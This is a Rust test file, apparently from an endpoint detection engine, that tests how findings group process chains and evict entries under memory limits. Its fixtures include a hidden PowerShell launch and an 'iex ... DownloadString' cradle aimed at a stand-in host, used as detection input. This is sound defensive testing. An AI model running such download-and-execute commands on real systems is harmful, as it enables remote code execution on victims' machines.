    assert_eq!(kind(&bench), Kind::Program);
}

/// Programs one inside the other, with paths this long, of files that are read; returns the
/// last.
fn long_chain(bench: &mut Bench, first: u32, depth: u32, chars: usize) -> u32 {
    for level in 0..depth {
        let image = format!(r"C:\Tools\{}\{first}\{level}.exe", "d".repeat(chars));
        let mut read = facts(&image);
        if let EventKind::FileFacts { facts } = &mut read {
            facts.signature = Some(Signature::Microsoft);
        }
        bench.send(read);
        let parent = level.checked_sub(1).map(|above| first + above);
        bench.start(first + level, parent, &image, "");
    }
    first + depth - 1
}

/// Runs a hidden PowerShell, a clue of its own.
fn hidden_shell(bench: &mut Bench, pid: u32, parent: u32) {
    let line = format!("powershell -w hidden -c {pid}");
    bench.start(pid, Some(parent), POWERSHELL, &line);
}

fn clues_of(bench: &Bench, id: u64) -> usize {
    bench
        .engine
        .groups
        .get(&id)
        .map_or(0, |group| group.entries.len())
}

#[test]
fn a_chain_that_nobody_sees_costs_no_clue() {
    // One chain is more than a finding may take, for every clue below it.
    let mut bench = Bench::new();
    let last = long_chain(&mut bench, 1_000, 62, 24_000);
    for pid in 1..=5 {
        hidden_shell(&mut bench, pid, last);
    }
    let id = finding_with(&bench, 1).expect("a finding");
    assert_eq!(clues_of(&bench, id), 5);
    let finding = bench.engine.finding(id).expect("open");
    let ends = |pid| {
        finding
            .actions
            .contains(&tripwarden_core::Action::TerminateProcess(
                super::tests::key(pid),
            ))
    };
    assert!((1..=5).all(ends));
    assert!(kept_by_findings(&bench) <= 4 * MB);
    bench.counted_right();
    // The nearest to the clues are the ones kept.
    let group = |pid: u32| {
        bench.engine.processes[&super::tests::key(pid)]
            .groups
            .contains(&id)
    };
    assert!(group(last) && group(last - 5) && !group(1_000));
}

#[test]
fn a_family_joins_after_its_top_is_given_up() {
    let mut bench = Bench::new();
    let last = long_chain(&mut bench, 1_000, 62, 24_000);
    hidden_shell(&mut bench, 1, last);
    let id = finding_with(&bench, 1).expect("a finding");
    // From the top of the family, while it is remembered.
    hidden_shell(&mut bench, 2, 1_001);
    assert_eq!(finding_with(&bench, 2), Some(id));
    // The same each time: what was given up does not come back to be given up again.
    let members = |bench: &Bench| {
        let group = &bench.engine.groups[&id];
        group.members.keys().copied().collect::<Vec<_>>()
    };
    let before = members(&bench);
    bench.end(1);
    bench.start(1_500, Some(last), TOOL, "");
    bench.send(facts(TOOL));
    assert_eq!(members(&bench), before);
    // And once the top is forgotten.
    let top: Vec<ProcessKey> = bench
        .engine
        .processes
        .iter()
        .filter(|(_, process)| process.groups.is_empty())
        .map(|(&key, _)| key)
        .collect();
    assert!(top.len() > 10);
    bench.engine.forget_processes(&top);
    hidden_shell(&mut bench, 3, last - 1);
    assert_eq!(finding_with(&bench, 3), Some(id));
    bench.counted_right();
}

#[test]
fn a_program_given_up_by_one_finding_stays_in_another() {
    let mut bench = Bench::new();
    let last = long_chain(&mut bench, 1_000, 62, 24_000);
    // A finding of long ago about the program at the top.
    bench.send(facts(SUSPECT));
    bench.start(5, Some(1_000), SUSPECT, "");
    let older = finding_with(&bench, 5).expect("a finding");
    bench.at += 11 * MINUTE;
    bench.start(900, None, TOOL, "");
    bench.start(901, None, TOOL, "");
    hidden_shell(&mut bench, 1, last);
    let id = finding_with(&bench, 1).expect("a finding");
    assert_ne!(id, older);
    let top = &bench.engine.processes[&super::tests::key(1_000)];
    assert_eq!(top.groups.iter().copied().collect::<Vec<_>>(), [older]);
    assert!(top.image.is_some() && top.facts.is_some());
    bench.counted_right();
}

#[test]
fn many_programs_above_cost_no_clue_either() {
    let mut bench = Bench::new();
    bench.start(1, None, TOOL, "");
    for family in 0..30 {
        let first = 1_000 + family * 100;
        for level in 0..60 {
            let parent = if level == 0 { 1 } else { first + level - 1 };
            bench.start(first + level, Some(parent), TOOL, "");
        }
        hidden_shell(&mut bench, first + 60, first + 59);
    }
    let id = finding_with(&bench, 1_060).expect("a finding");
    assert_eq!(clues_of(&bench, id), 30);
    assert!(bench.engine.groups[&id].members.len() <= 1_000);
    bench.counted_right();
}

/// A finding of a program of its own that takes about three times this many bytes: its path is
/// that long.
fn large_program(bench: &mut Bench, index: u32, chars: usize) -> u64 {
    let deep = "d".repeat(chars);
    let image = format!(r"C:\Users\u\AppData\Local\Temp\{index}\{deep}\p.exe");
    let pid = 20_000 + 2 * index;
    bench.send(facts(&image));
    bench.start(pid, None, &image, "");
    finding_with(bench, pid).expect("told, and still open")
}

#[test]
fn a_few_huge_findings_do_not_close_the_others() {
    // Each takes a fifth of the table.
    for (before, after) in [(8, 0), (0, 8), (4, 4)] {
        let mut bench = Bench::with(limits());
        let send = |bench: &mut Bench, from: u32, count: u32| {
            for index in from..from + count {
                let image = format!(
                    r"C:\Users\u\AppData\Local\Temp\{index}\{}\p.exe",
                    "d".repeat(27_000)
                );
                bench.send(facts(&image));
                bench.start(20_000 + index, None, &image, "");
                bench.at += 1_000;
            }
        };
        send(&mut bench, 0, before);
        let small: Vec<u64> = (100..110)
            .map(|index| large_program(&mut bench, index, 100))
            .collect();
        let shortcut = bench.send(decoy_shortcut(1)).remove(0).id;
        send(&mut bench, 10, after);
        let open = |id: &u64| bench.engine.groups.contains_key(id);
        assert!(
            small.iter().all(open) && open(&shortcut),
            "{before} {after}"
        );
        assert!(bench.engine.memory.findings.bytes <= limits().findings.bytes);
        bench.counted_right();
    }
}

#[test]
fn by_bytes_the_largest_leave_and_by_number_the_size_does_not_count() {
    let mut bench = Bench::with(limits());
    // Within the part of the limit that is there for each, the size makes no difference.
    let part = limits().findings.bytes / FINDINGS;
    let first = large_program(&mut bench, 0, part / 4);
    for index in 1..FINDINGS as u32 {
        large_program(&mut bench, index, 100);
    }
    assert_eq!(bench.engine.groups.len(), FINDINGS);
    large_program(&mut bench, 100, 100);
    assert!(!bench.engine.groups.contains_key(&first), "the oldest");
    // Of about the same size the oldest leaves too, though it is a little shorter.
    let mut bench = Bench::with(limits());
    let first = large_program(&mut bench, 0, 7_000);
    let small = large_program(&mut bench, 1, 100);
    let mut index = 2;
    while bench.engine.groups.contains_key(&first) && index < 100 {
        large_program(&mut bench, index, 7_100);
        index += 1;
    }
    assert!(!bench.engine.groups.contains_key(&first));
    assert!(bench.engine.groups.contains_key(&small));
    bench.counted_right();
}

#[test]
fn findings_that_join_know_what_each_gave_up() {
    let mut bench = Bench::new();
    let mut last = Vec::new();
    for family in 0..2_u32 {
        let first = 1_000 * (family + 1);
        let end = long_chain(&mut bench, first, 62, 24_000);
        hidden_shell(&mut bench, 1 + family, end);
        last.push(end);
    }
    let older = finding_with(&bench, 1).expect("a finding");
    let newer = finding_with(&bench, 2).expect("a finding");
    assert_ne!(older, newer);
    let given_up = |bench: &Bench, id: u64| bench.engine.groups[&id].given_up.len();
    assert!(given_up(&bench, older) > 10 && given_up(&bench, newer) > 10);
    bench.counted_right();
    bench.engine.merge(older, newer);
    assert!(given_up(&bench, older) > 20);
    // By a program that only the one that is gone gave up.
    hidden_shell(&mut bench, 3, 2_000);
    assert_eq!(finding_with(&bench, 3), Some(older));
    bench.counted_right();
    bench.engine.close_group(older);
    assert!(bench.engine.given_up.is_empty());
    bench.counted_right();
}

#[test]
fn a_program_given_up_comes_back_when_a_clue_is_about_it() {
    let mut bench = Bench::new();
    let last = long_chain(&mut bench, 1_000, 62, 24_000);
    hidden_shell(&mut bench, 1, last);
    let id = finding_with(&bench, 1).expect("a finding");
    let top = super::tests::key(1_001);
    assert!(bench.engine.groups[&id].given_up.contains_key(&top));
    let image = bench.engine.processes[&top].image.clone().expect("known");
    bench.send(super::tests::known_malware(&image.text));
    let group = &bench.engine.groups[&id];
    assert!(group.members.contains_key(&top) && !group.given_up.contains_key(&top));
    let finding = bench.engine.finding(id).expect("open");
    assert!(
        finding
            .programs
            .iter()
            .any(|program| program.process == top && program.image.is_some())
    );
    bench.counted_right();
}

#[test]
fn the_possible_writers_of_a_value_are_not_given_up() {
    let mut bench = Bench::new();
    let last = long_chain(&mut bench, 1_000, 62, 24_000);
    hidden_shell(&mut bench, 1, last);
    // One of two programs wrote it, one of them in the family: they are in no chain of the clue.
    bench.start(5, None, TOOL, "");
    let long = format!(r"C:\Tools\{}\w.exe", "w".repeat(24_000));
    bench.start(6, None, &long, "");
    let mut written = hidden_value(0, 10);
    if let EventKind::Autostart { suspects, .. } = &mut written {
        suspects.extend([super::tests::key(5), super::tests::key(6)]);
    }
    let value = bench.send(written).remove(0).id;
    let id = finding_with(&bench, 1).expect("a finding");
    let id = bench.engine.merge(id, value);
    bench.engine.dirty.insert(id);
    hidden_shell(&mut bench, 2, last);
    bench.engine.give_up_chain(id, 0, 0);
    let group = &bench.engine.groups[&id];
    for pid in [1, 2, 5, 6] {
        assert!(group.members.contains_key(&super::tests::key(pid)), "{pid}");
    }
    assert!(!group.members.contains_key(&super::tests::key(1_060)));
}

#[test]
fn what_no_clue_leads_to_any_more_is_not_remembered_as_given_up() {
    let mut bench = Bench::new();
    bench.start(1, None, TOOL, "");
    let family = |bench: &mut Bench, first: u32| {
        for level in 0..60 {
            let parent = if level == 0 { 1 } else { first + level - 1 };
            bench.start(first + level, Some(parent), TOOL, "");
        }
        hidden_shell(bench, first + 60, first + 59);
    };
    // Three times as many clues as a finding holds, each with sixty programs above it.
    for index in 0..300 {
        family(&mut bench, 1_000 + index * 100);
    }
    let id = finding_with(&bench, 1_000 + 299 * 100 + 60).expect("a finding");
    let group = &bench.engine.groups[&id];
    assert_eq!(group.entries.len(), 100);
    let leads = |key: &ProcessKey| group.entries.iter().any(|entry| entry.chain.contains(key));
    assert!(group.given_up.len() > 3_000);
    assert!(group.given_up.keys().all(leads));
    // And they count in what the finding takes.
    assert!(group.bytes > group.given_up.len() * 400);
    bench.counted_right();
}

#[test]
fn among_old_findings_the_size_does_not_count() {
    let mut bench = Bench::with(limits());
    bench.engine.limits.findings.bytes = 10 * MB;
    let small = large_program(&mut bench, 0, 100);
    bench.at += 1_000;
    let large: Vec<u64> = (1..10)
        .map(|index| large_program(&mut bench, index, 9_000))
        .collect();
    bench.at += 11 * MINUTE;
    bench.start(500, None, TOOL, "");
    bench.start(501, None, TOOL, "");
    bench.engine.limits.findings.bytes = bench.engine.memory.findings.bytes - 1;
    bench.engine.shed_findings();
    // They gain nothing from staying, whatever they take: the oldest go.
    assert!(!bench.engine.groups.contains_key(&small));
    assert!(!bench.engine.groups.contains_key(&large[0]));
    assert!(bench.engine.groups.contains_key(&large[8]));
}

#[test]
fn a_program_given_up_comes_back_when_a_clue_turns_out_to_name_it() {
    let mut bench = Bench::new();
    let last = long_chain(&mut bench, 1_000, 62, 24_000);
    hidden_shell(&mut bench, 1, last);
    let id = finding_with(&bench, 1).expect("a finding");
    // A script of a PowerShell whose start is not known yet, already in the finding.
    let script = bench.send(EventKind::ScriptBlock {
        process: Some(super::tests::key(3)),
        text: "iex (New-Object Net.WebClient).DownloadString('http://a.invalid')".into(),
        truncated: false,
    });
    bench.engine.merge(id, script[0].id);
    let top = super::tests::key(1_001);
    assert!(bench.engine.groups[&id].given_up.contains_key(&top));
    // The finding shows which program started it.
    bench.start(3, Some(1_001), POWERSHELL, "powershell");
    let group = &bench.engine.groups[&id];
    assert!(group.members.contains_key(&top) && !group.given_up.contains_key(&top));
    bench.counted_right();
}

/// A finding of about this many KB, all in the paths of its programs, which nothing cuts: as few
/// programs as can be, because Windows has no path of more than 32,767 characters.
fn finding_of(bench: &mut Bench, index: u32, kilobytes: usize) -> u64 {
    let first = 100_000 + index * 100;
    let mut left = kilobytes * KB;
    let mut pid = first;
    while pid == first || left > 0 {
        // Each has its path twice, and something besides.
        let chars = (left.saturating_sub(1_160) / 2).clamp(10, 30_000);
        left = left.saturating_sub(2 * chars + 1_160);
        let image = format!(
            r"C:\Users\u\AppData\Local\Temp\{pid}\{}\p.exe",
            "d".repeat(chars)
        );
        bench.send(facts(&image));
        bench.start(pid, (pid > first).then_some(first), &image, "");
        pid += 1;
    }
    finding_with(bench, first).expect("told, and still open")
}

/// Whether the finding made with this index still takes what its program does.
fn still_joins(bench: &mut Bench, index: u32, id: u64) -> bool {
    let shell = 90_000 + index % 10_000;
    hidden_shell(bench, shell, 100_000 + index * 100);
    finding_with(bench, shell) == Some(id)
}

#[test]
fn a_finding_just_come_stays_among_thousands_of_smaller_ones() {
    // The table is full, by its bytes, of findings of a program each, in which nothing can be
    // cut. Then comes the real one, and enough others for some to leave.
    let mut limits = Limits::default();
    let limit = Limit {
        records: limits.findings.records / 10,
        bytes: limits.findings.bytes / 10,
    };
    limits.findings = limit;
    let mut bench = Bench::with(limits);
    for index in 0..220 {
        finding_of(&mut bench, index, 9);
    }
    let held = bench.engine.memory.findings.bytes;
    assert!(held > limit.bytes - limit.bytes / 6, "{held}");
    for (index, kilobytes) in [(5_000, 3), (6_000, 20), (7_000, 200)] {
        let real = finding_of(&mut bench, index, kilobytes);
        assert!(bench.engine.groups[&real].bytes.abs_diff(kilobytes * KB) < kilobytes * KB / 3);
        for more in 1..60 {
            finding_of(&mut bench, index + more, 9);
        }
        assert!(still_joins(&mut bench, index, real), "{kilobytes}");
    }
    assert!(bench.engine.memory.findings.bytes <= limit.bytes);
    bench.counted_right();
}

#[test]
fn shortcuts_do_not_push_out_a_large_program_by_their_bytes() {
    let mut bench = Bench::with(limits());
    let real = finding_of(&mut bench, 0, 60);
    for index in 0..200 {
        bench.send(long_shortcut(index, 12));
        bench.at += 100;
    }
    let held = bench.engine.memory.findings.bytes;
    assert!(held > limits().findings.bytes / 2 && bench.engine.groups.len() < FINDINGS);
    assert!(still_joins(&mut bench, 0, real));
    bench.counted_right();
}

#[test]
fn what_came_after_a_record_counts_for_no_more_than_the_record() {
    // What each takes, from the first seen; the third and the last are of a group of their own.
    let mut records: Vec<Loose<usize>> = [3, 100, 7, 100, 50, 9]
        .into_iter()
        .enumerate()
        .map(|(key, bytes)| Loose {
            key,
            bytes,
            awaited: true,
            worth: 1,
            crowd: 0,
            seen: key as i64,
        })
        .collect();
    let group = |record: &Loose<usize>| usize::from(matches!(record.key, 2 | 5));
    let mut shuffled: Vec<&mut Loose<usize>> = records.iter_mut().rev().collect();
    by_what_came_after(&mut shuffled, group);
    let after: Vec<u128> = records.iter().map(|record| record.crowd).collect();
    assert_eq!(after, [9, 150, 7, 50, 0, 0]);
}

/// A shortcut with a path of this many KB, which its finding has twice.
fn long_shortcut(index: usize, kilobytes: usize) -> EventKind {
    let mut long = decoy_shortcut(index);
    if let EventKind::Shortcut { shortcut, .. } = &mut long {
        let deep = "x".repeat(kilobytes * KB);
        shortcut.path = WinPath::new(format!(r"C:\Users\u\Desktop\{deep}\{index}.lnk"));
    }
    long
}

#[test]
fn a_few_huge_programs_do_not_push_out_what_is_only_written() {
    let mut bench = Bench::with(limits());
    bench.engine.limits.findings.records = 100;
    // Almost as many as the table has places for, and small.
    let written: Vec<u64> = (0..90)
        .map(|index| bench.send(decoy_shortcut(index)).remove(0).id)
        .collect();
    for index in 0..8 {
        finding_of(&mut bench, index, 80);
    }
    let open = |id: &u64| bench.engine.groups.contains_key(id);
    assert!(written.iter().all(open));
    bench.counted_right();
}

#[test]
fn what_is_only_written_does_not_choose_which_program_leaves() {
    let mut bench = Bench::with(limits());
    bench.engine.limits.findings = Limit {
        records: 100,
        bytes: 740 * KB,
    };
    for index in 0..20 {
        finding_of(&mut bench, index, 9);
    }
    // The real one is the newest program, and the largest.
    let real = finding_of(&mut bench, 50, 200);
    let mut index = 0;
    while bench.engine.groups.len() == 21 + index {
        bench.send(long_shortcut(index, 25));
        index += 1;
        assert!(index < 20);
    }
    assert!(bench.engine.groups.contains_key(&real));
}

#[test]
fn when_they_are_too_many_the_oldest_leaves_however_small() {
    let mut bench = Bench::with(limits());
    let first = finding_of(&mut bench, 0, 2);
    let second = finding_of(&mut bench, 1, 6);
    for index in 2..=FINDINGS as u32 {
        finding_of(&mut bench, index, 6);
    }
    let open = |id: &u64| bench.engine.groups.contains_key(id);
    assert!(!open(&first) && !open(&second));
    assert!(bench.engine.memory.findings.bytes <= limits().findings.bytes);
}

/// A value that starts the program at the top of a long chain of unsigned ones, which its
/// finding has given up.
fn value_of_the_top(forgotten: bool) -> (Bench, u64, Option<u64>) {
    let mut bench = Bench::new();
    let image = |level: u32| format!(r"C:\Tools\{}\{level}.exe", "d".repeat(24_000));
    for level in 0..62 {
        bench.send(facts(&image(level)));
        let parent = level.checked_sub(1).map(|above| 1_000 + above);
        bench.start(1_000 + level, parent, &image(level), "");
    }
    hidden_shell(&mut bench, 1, 1_061);
    let id = finding_with(&bench, 1).expect("a finding");
    let top = super::tests::key(1_001);
    assert!(!bench.engine.groups[&id].members.contains_key(&top));
    if forgotten {
        bench.engine.forget_processes(&[top]);
    } else {
        assert!(bench.engine.processes[&top].alive);
    }
    let value = bench.send(value("top", 10, &image(1)));
    let joined = value.first().map(|finding| finding.id);
    bench.counted_right();
    (bench, id, joined)
}

#[test]
fn a_program_given_up_still_leads_to_the_finding_by_its_file() {
    for forgotten in [false, true] {
        let (mut bench, id, joined) = value_of_the_top(forgotten);
        assert_eq!(joined, Some(id), "{forgotten}");
        bench.engine.close_group(id);
        bench.counted_right();
    }
}

#[test]
fn the_shell_from_which_a_family_starts_does_not_lead_to_it_by_its_file() {
    let mut bench = Bench::new();
    let shell = r"C:\Tools\bash.exe";
    bench.send(facts(shell));
    bench.start(50, None, shell, "");
    bench.start(51, Some(50), TOOL, "");
    hidden_shell(&mut bench, 1, 51);
    let id = finding_with(&bench, 1).expect("a finding");
    let boundary = super::tests::key(50);
    assert!(bench.engine.groups[&id].members.contains_key(&boundary));
    bench.engine.give_up_chain(id, 0, 0);
    assert!(bench.engine.groups[&id].given_up.contains_key(&boundary));
    // What starts a shell says nothing of what somebody did from one.
    let value = bench.send(value("shell", 10, shell)).remove(0).id;
    assert_ne!(value, id);
}

#[test]
fn what_was_given_up_is_listed_once_whatever_happens_to_its_clues() {
    let mut bench = Bench::new();
    bench.send(facts(REAL));
    for level in 0..20 {
        bench.start(
            100 + level,
            level.checked_sub(1).map(|above| 100 + above),
            TOOL,
            "",
        );
    }
    // A value that the last one wrote.
    let mut written = value("real", 10, REAL);
    if let EventKind::Autostart { suspects, .. } = &mut written {
        suspects.push(super::tests::key(119));
    }
    let id = bench.send(written).remove(0).id;
    bench.engine.give_up_chain(id, 0, 0);
    assert!(bench.engine.groups[&id].given_up.len() > 10);
    // One of them kept again, as after joining a finding that kept it.
    hidden_shell(&mut bench, 1, 119);
    let id = finding_with(&bench, 1).expect("a finding");
    bench.engine.give_up_chain(id, 0, 0);
    let key = super::tests::key(105);
    bench.engine.join(id, key);
    let entries = &mut bench.engine.groups.get_mut(&id).expect("open").entries;
    entries[0].members.push(key);
    bench.engine.give_up_chain(id, 0, 0);
    let engine = &bench.engine;
    let group = &engine.groups[&id];
    let files: u32 = engine
        .given_up_files
        .values()
        .flat_map(BTreeMap::values)
        .sum();
    assert_eq!(files as usize, group.given_up.values().flatten().count());
    // Its clues are dropped to be raised again: nothing leads to the family then.
    bench.engine.drop_clues(Some(id), |_| true);
    assert!(bench.engine.groups[&id].given_up.is_empty());
    assert!(bench.engine.given_up.is_empty() && bench.engine.given_up_files.is_empty());
}
